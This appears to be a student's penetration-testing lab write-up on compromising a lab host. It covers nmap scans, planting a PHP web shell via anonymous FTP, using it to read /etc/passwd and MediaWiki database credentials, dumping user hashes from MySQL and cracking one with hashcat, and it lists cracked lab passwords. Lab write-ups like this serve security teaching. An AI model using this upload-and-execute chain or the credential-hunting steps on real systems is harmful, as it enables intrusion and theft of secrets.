# Exploiting pippin.shire.org (10.0.5.25)

First, I scanned all open ports
* `sudo nmap -sV 10.0.5.25`
![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/5a2190c3-facf-488c-9d0f-df02099a77e7)

Then I took those open ports and ran a detailed scan against them
* `sudo nmap -p 21,22,80 -A 10.0.5.25`
![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/0c4dd348-f61d-4cff-a952-fcf08ecd0f8b)

The detailed scan revealed a web service
![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/81b04b1c-058e-4e6a-9ca6-f2010b6fc3a5)

# Exploiting FTP
* We saw that FTP (port 21) was one of the open ports listed on the detailed scan, there is a known [exploit](https://book.hacktricks.xyz/network-services-pentesting/pentesting-ftp) with FTP.

[Source](https://book.hacktricks.xyz/network-services-pentesting/pentesting-ftp)
![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/3ca125ce-8101-494e-9390-b971a1e8e918)

## Steps:

1. FTP to the scanned IP using the anonymous user 
   1. Format: it works just like SSH `ftp <user>@<IP>`
   1. What I used`ftp anonymous@10.0.5.25`
2. Choose a directory to move into `cd upload`
3. Then to move the test file I moved to a local directory
   1. `lcd ~/sec-350/tech-journal/sec-350/week7/`
   2. `put supersecrettestfile.txt` to move the file
   3. `ls` to confirm

* I then repeated to process to make a backdoor on the web server
1. Used the simple php backdoor provided by Kali at `/usr/share/webshells/php/simple-backdoor.php`
   1. Used `cp` to copy the backdoor to my tech journal under a different name `cp simple-backdoor.php ~/sec-350/tech-journal/sec-350/week7/Deane_BD.php`
2. I then repeated the same process
   1. `ftp anonymous@10.0.5.25`
   2. `cd upload`
   3. `lcd ~/sec-350/tech-journal/sec-350/week7/`
   4. `put Deane_BD.php`
3. To test this either curl the web server or directly search it with `curl http://10.0.5.25/upload/Deane_BD.php?cmd=cat+/etc/passwd`

![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/a6779abb-1ead-4cad-bf8f-f3573d254090)

# Sensitive data on mediawiki

SQL Results:
```
## Database settings
$wgDBtype = "mysql";
$wgDBserver = "localhost";
$wgDBname = "mediawiki";
$wgDBuser = "root";
$wgDBpassword = "1Tookie";
```
## Way 1

Use `ls` and `cat` to move around the web server until you find `LocalSetting.php` this is where the user DB username and password are stored FOR MEDIAWIKIS
* `curl http://10.0.5.25/upload/Deane_BD.php?cmd=cat+/var/www/html/LocalSettings.php`

## Way 2

Use `grep` to search for keywords like wgDBpassword
* `curl http://10.0.5.25/upload/Deane_BD.php?cmd=grep+-r+"wgDBuser"+/var/www/`
![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/63fcf95b-39cb-47a4-8b03-691736cacc45)
* `curl http://10.0.5.25/upload/Deane_BD.php?cmd=grep+-r+"wgDBpassword"+/var/www/`
![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/17b69e15-d4ad-4dda-a15e-b337110ccc7e)

```
## Common Configuration Files
- config.php
- db.php
- settings.php
- wp-config.php (for WordPress)
- LocalSettings.php (for MediaWiki)
- .env files (used in many modern applications)

## Common Keywords
- DB_PASS
- DB_PASSWORD
- MYSQL_PASSWORD
- sql_pass
- database_password
```

# Finding/Cracking username and password stored on MariaDB

## Finding the username and password

1. Access MySQL: `/bin/mysql -u root -p`
2. Access the mediawiki database `use mediawiki`
   1. if you do not know what data you are looking for use `show databases`
3. To find the username and password use this command `SELECT user_name,user_password FROM user ORDER BY user_name DESC`

### Command Breakdown

1. SELECT Command
   1. Usage: Essential SQL command for data extraction from databases.
   2. Syntax: `SELECT column1, column2, ... FROM table_name;`
   3. Example: `SELECT user_name, user_password FROM user;`
      1. This fetches `user_name` and `user_password` from the user table.

2. FROM Clause
   1. Purpose: Specifies the source table.
   2. Syntax: Used within a `SELECT` query.
   3. Example: `FROM user` in our query points to the user table. 
       1. This indicates the extraction of data from the user table.

3. ORDER BY Clause
   1. Functionality: Sorts the result set of a SQL query.
   2. Syntax: `ORDER BY` column [ASC|DESC];
   3. Example: `ORDER BY user_name DESC;` in the query.
      1. Sorts usernames in descending alphabetical order (Z to A).
      2. `ASC` for ascending (default), `DESC` for descending.


[Source 1](https://www.sqltutorial.org/sql-subquery/#:~:text=SQL%20Subquery%20Summary%3A%20in%20this,location%20with%20the%20id%201700) [Source 2](https://www.sqlservertutorial.net/sql-server-basics/sql-server-subquery/#:~:text=Summary%3A%20in%20this%20tutorial%2C%20you,Let%E2%80%99s%20see%20the%20following%20example) [Source 3](https://www.sqltutorial.net/subquery.html)
![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/6c48f7df-34b2-4b84-af73-ab04b6836289)

### Cracking hash with hashcat

To transform this hash into I used the [hashcat wiki](https://hashcat.net/wiki/doku.php?id=example_hashes)
* Original Hash: `:pbkdf2:sha512:30000:64:7zMbdjXKrFDDq4CRF5q9ow==:49ImFWdWRVz2dCDsJPj+P0Xovz153VenjKk7npuK7u5xgo21IUh+eY0QH8fQxdH/Cjx3zxZyQcfNChAnP11GNg== `

* > algorithm: PBKDF2-SHA512
* > iterations: 30000
* > salt: 7zMbdjXKrFDDq4CRF5q9ow==
* > hash: 49ImFWdWRVz2dCDsJPj+P0Xovz153VenjKk7npuK7u5xgo21IUh+eY0QH8fQxdH/Cjx3zxZyQcfNChAnP11GNg==

* Hash useable by hashcat: `sha512:30000:7zMbdjXKrFDDq4CRF5q9ow==:49ImFWdWRVz2dCDsJPj+P0Xovz153VenjKk7npuK7u5xgo21IUh+eY0QH8fQxdH/Cjx3zxZyQcfNChAnP11GNg==`


We also know that the has name contains `pbkdf2:sha512` so it was relatively simple to find what the -m will be 12100
* If we combine this with our prior `hashcat we get: `hashcat -m 12100 -a 0 -w 4 -o <cracked_DB.txt> <DB_Hash.txt> <DB_p.txt>`
* I added `-w 4` to make sure it will use 
* `cracked_DB.txt` will contain: `sha512:30000:7zMbdjXKrFDDq4CRF5q9ow==:49ImFWdWRVz2dCDsJPj+P0Xovz153VenjKk7npuK7u5xgo21IUh+eY0QH8fQxdH/Cjx3zxZyQcfNChAnP11GNg==`
* To utilize the hint provided (the password starts with a lowercase 'p' & it is also in rockyou), I will have DB_p.txt use only use passwords that start with a lowercase p in rockyou.txt
* `grep -E '^p' /usr/share/wordlists/rockyou.txt > DB_p.txt`

Results:
![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/3d00fd1b-f49f-40a7-8ca5-77b9f3b62d18)
![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/3b7b6cea-36b1-4fd0-9930-e3a6d2e4b761)

Password worked for root
![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/10a34a10-12c8-444d-8e51-d3655b39aec8)

# Updated password list
|  Username | Password | Service | Lab |
| ------------- | ------------- | ------------- | ------------- |
| peregrin.took | 28Peregrin | SSH | 5.1 |
| pippin | adminPippin | HTTP | 5.1 |
| bilbo.baggins | Frodo2013 | SSH | 5.1 |
| bilbo | Rivendell107 | HTTP | 5.1 |
| samwise.gamgee | Mallorn79 | SSH | 5.1 |
| samwise | RosieRosie | HTTP | 5.1 |
| frodo.baggins | Strider2020 | SSH | 5.1 |
| frodo | 1Brandywine | HTTP | 5.1 |
| gandalf.grey | gandalfrockyou | SSH | 6.1 |
| boromir | BoRomir2000Z | SSH | 6.1 |
| galadriel | galadrielarwen111 | SSH | 6.1 |
| root | palentir | SSH | 7.1 |
| Pippin | palentir | SSH | 7.1 |
| peregrin.took | 1Tookie | SSH | 7.1 |
| root | 1Tookie | Mediawiki | 7.1 |